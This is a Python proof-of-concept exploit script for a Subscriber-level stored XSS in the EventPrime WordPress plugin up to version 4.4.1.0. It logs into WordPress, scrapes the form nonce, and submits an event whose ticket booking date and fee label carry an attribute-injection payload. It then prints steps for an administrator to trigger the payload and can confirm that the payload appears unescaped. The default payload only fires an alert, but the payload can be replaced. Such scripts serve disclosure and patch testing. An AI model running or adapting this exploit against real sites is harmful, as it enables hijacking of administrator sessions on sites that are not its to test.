#!/usr/bin/env python3
import argparse
import getpass
import json
import os
import re
import sys
from datetime import date, timedelta
from urllib.parse import urlencode, urlsplit, urlunsplit

try:
    import requests
except ImportError:
    sys.exit("[-] Missing dependency: pip install requests")

requests.packages.urllib3.disable_warnings()  # noqa: E402

DEFAULT_PAYLOAD = "' onmouseover='alert(document.domain)' x='"
USER_AGENT = "EventPrime-Stored-XSS-PoC/1.0"


def eprint(*args, **kwargs):
    print(*args, file=sys.stderr, **kwargs)


def find_login_url(session, page_url, timeout, verify):
    """Find wp-login.php by walking up the URL path."""
    parsed = urlsplit(page_url)
    path = parsed.path.rstrip("/")
    parts = path.split("/") if path else [""]

    candidates = []
    for i in range(len(parts), 0, -1):
        root = "/".join(parts[:i]).rstrip("/")
        candidate = urlunsplit(
            (parsed.scheme, parsed.netloc, root + "/wp-login.php", "", "")
        )
        if candidate not in candidates:
            candidates.append(candidate)

    for candidate in candidates:
        try:
            response = session.get(candidate, timeout=timeout, verify=verify)
            if response.status_code == 200 and (
                'name="log"' in response.text or 'id="user_login"' in response.text
            ):
                return candidate, response
        except requests.RequestException:
            continue

    return None, None


def wp_login(session, page_url, username, password, timeout, verify):
    login_url, login_page = find_login_url(session, page_url, timeout, verify)
    if not login_url:
        raise RuntimeError("Could not locate wp-login.php")

    # Make sure the test cookie is set.
    if login_page is None:
        session.get(login_url, timeout=timeout, verify=verify)

    response = session.post(
        login_url,
        data={
            "log": username,
            "pwd": password,
            "wp-submit": "Log In",
            "redirect_to": login_url.rsplit("/", 1)[0] + "/wp-admin/",
            "testcookie": "1",
        },
        timeout=timeout,
        verify=verify,
        allow_redirects=True,
    )

    logged_in = any(
        cookie.name.startswith("wordpress_logged_in_")
        for cookie in session.cookies
    )
    if not logged_in:
        if 'id="login_error"' in response.text or "login_error" in response.text:
            raise RuntimeError(
                "WordPress login failed for user %r (check credentials)." % username
            )
        raise RuntimeError("WordPress login failed (no auth cookie received).")

    return login_url


def extract_nonce(html):
    match = re.search(r'"fes_nonce"\s*:\s*"([^"]+)"', html)
    if not match:
        match = re.search(r"fes_nonce\s*[:=]\s*['\"]([^'\"]+)['\"]", html)
    return match.group(1) if match else None


def extract_ajax_url(html, fallback_url):
    match = re.search(r'"ajaxurl"\s*:\s*"([^"]+)"', html)
    if match:
        return match.group(1).replace("\\/", "/").replace("\\u0026", "&")

    # Derive the WordPress root from the REST API discovery link when possible.
    match = re.search(
        r'rel=["\']https://api\.w\.org/["\']\s+href=["\']([^"\']+)', html
    )
    if match:
        rest_root = match.group(1).replace("\\/", "/")
        root = rest_root.split("/wp-json", 1)[0]
        return root.rstrip("/") + "/wp-admin/admin-ajax.php"

    # Last resort: strip the last path segment from the FES page URL.
    parsed = urlsplit(fallback_url)
    path = parsed.path.rstrip("/")
    root = path.rsplit("/", 1)[0]
    return urlunsplit(
        (parsed.scheme, parsed.netloc, root + "/wp-admin/admin-ajax.php", "", "")
    )


def build_event_data(payload, event_name):
    start = date.today() + timedelta(days=1)
    end = start

    ticket = {
        "id": "",
        "name": "XSS PoC Ticket",
        "description": "Stored XSS proof of concept",
        "price": "10",
        "special_price": "",
        "capacity": "100",
        "icon": "",
        "em_ticket_start_booking_type": "custom_date",
        "em_ticket_start_booking_date": payload,
        "em_ticket_start_booking_time": "10:00",
        "em_ticket_ends_booking_type": "custom_date",
        "em_ticket_ends_booking_date": end.isoformat(),
        "em_ticket_ends_booking_time": "23:59",
        "ep_additional_ticket_fee_data": [
            {"label": payload, "value": "1"}
        ],
        "min_ticket_no": "1",
        "max_ticket_no": "10",
    }

    return {
        "em_name": event_name,
        "em_descriptions": "EventPrime stored XSS proof of concept.",
        "em_start_date": start.isoformat(),
        "em_start_time": "10:00",
        "em_end_date": end.isoformat(),
        "em_end_time": "12:00",
        "em_enable_booking": "bookings_on",
        "em_ticket_individual_data": json.dumps([ticket]),
    }


def submit_payload(session, ajax_url, nonce, event_data, timeout, verify):
    response = session.post(
        ajax_url,
        data={
            "action": "ep_save_frontend_event_submission",
            "security": nonce,
            # EventPrime calls parse_str() on this value, so this is a
            # URL-encoded query string. requests will encode it once more as
            # the value of the "data" form field.
            "data": urlencode(event_data),
        },
        timeout=timeout,
        verify=verify,
    )
    return response


def fetch_nonce_and_ajax(session, args, verify):
    print("[*] Fetching FES page: %s" % args.url)
    page = session.get(args.url, timeout=args.timeout, verify=verify)
    if page.status_code != 200:
        raise RuntimeError("FES page returned HTTP %d" % page.status_code)

    nonce = extract_nonce(page.text)
    if not nonce:
        raise RuntimeError(
            "Could not find fes_nonce. Is the page an [em_event_submit_form] page?"
        )

    ajax_url = extract_ajax_url(page.text, page.url)
    print("[+] fes_nonce: %s" % nonce)
    print("[+] admin-ajax.php: %s" % ajax_url)
    return nonce, ajax_url


def main():
    parser = argparse.ArgumentParser(
        description="EventPrime <= 4.4.1.0 Subscriber+ Stored XSS PoC"
    )
    parser.add_argument(
        "--url",
        required=True,
        help="URL of the Frontend Event Submission page, e.g. http://target/submit-event/",
    )
    parser.add_argument("--username", help="WordPress username (Subscriber)")
    parser.add_argument("--password", help="WordPress password")
    parser.add_argument(
        "--payload",
        default=DEFAULT_PAYLOAD,
        help="HTML attribute-injection payload (default: %(default)s)",
    )
    parser.add_argument(
        "--event-name",
        default="EventPrime XSS PoC",
        help="Title of the event that will be created",
    )
    parser.add_argument(
        "--verify-url",
        help="Optional published event URL. Checks the returned HTML for the unescaped payload.",
    )
    parser.add_argument("--timeout", type=float, default=20.0)
    parser.add_argument(
        "--insecure",
        action="store_true",
        help="Disable TLS certificate verification",
    )
    args = parser.parse_args()

    args.username = args.username or os.environ.get("EP_USERNAME")
    args.password = args.password or os.environ.get("EP_PASSWORD")

    verify = not args.insecure
    session = requests.Session()
    session.headers.update({"User-Agent": USER_AGENT})

    if args.username and not args.password:
        args.password = getpass.getpass("WordPress password: ")

    def submit_once():
        nonce, ajax_url = fetch_nonce_and_ajax(session, args, verify)
        event_data = build_event_data(args.payload, args.event_name)
        response = submit_payload(
            session, ajax_url, nonce, event_data, args.timeout, verify
        )
        try:
            return response.json()
        except ValueError:
            raise RuntimeError(
                "Non-JSON response from admin-ajax.php (HTTP %d): %s"
                % (response.status_code, response.text[:300])
            )

    try:
        if args.username:
            print("[*] Logging in as %s ..." % args.username)
            wp_login(
                session, args.url, args.username, args.password, args.timeout, verify
            )
            print("[+] Logged in.")

        result = submit_once()

        if not result.get("success"):
            error = (result.get("data") or {}).get("error", "unknown error")
            if (
                "login required" in error.lower()
                and not args.username
                and sys.stdin.isatty()
            ):
                print(
                    "[!] Anonymous submission is disabled; a Subscriber account is required."
                )
                args.username = input("WordPress username (Subscriber): ").strip()
                args.password = getpass.getpass("WordPress password: ")
                print("[*] Logging in as %s ..." % args.username)
                wp_login(
                    session,
                    args.url,
                    args.username,
                    args.password,
                    args.timeout,
                    verify,
                )
                print("[+] Logged in.")
                # The nonce is session-bound, so fetch it again after login.
                result = submit_once()
                error = (result.get("data") or {}).get("error", "unknown error")

        if not result.get("success"):
            if "login required" in error.lower():
                raise RuntimeError(
                    "Submission rejected: %s\n"
                    "    Default EventPrime configuration requires a logged-in user.\n"
                    "    Re-run with --username <subscriber> --password <password> "
                    "or set EP_USERNAME/EP_PASSWORD." % error
                )
            raise RuntimeError("Submission failed: %s" % error)

        print("[+] Event submitted successfully.")
        print("[+] Payload stored in the ticket booking date and additional-fee label.")
        print()
        print("[*] Trigger the XSS as the victim:")
        print("    1. As an administrator, open Events -> the submitted draft -> Preview.")
        print("       (Or publish the event and open its public single-event page.)")
        print("    2. Click 'Get Tickets Now'.")
        print("    3. Hover the affected ticket.")
        print("    The payload fires alert(document.domain).")
        print()

        if args.verify_url:
            print("[*] Verifying published page: %s" % args.verify_url)
            check = session.get(args.verify_url, timeout=args.timeout, verify=verify)
            if check.status_code != 200:
                print("[-] Verification page returned HTTP %d." % check.status_code)
                return 2
            if args.payload in check.text:
                print("[+] CONFIRMED: raw payload found in data-ticket_data.")
                return 0
            print("[-] Payload was not found in the returned HTML. Is the event published?")
            return 2

        return 0

    except (RuntimeError, requests.RequestException) as error:
        eprint("[-] %s" % error)
        return 1


if __name__ == "__main__":
    sys.exit(main())
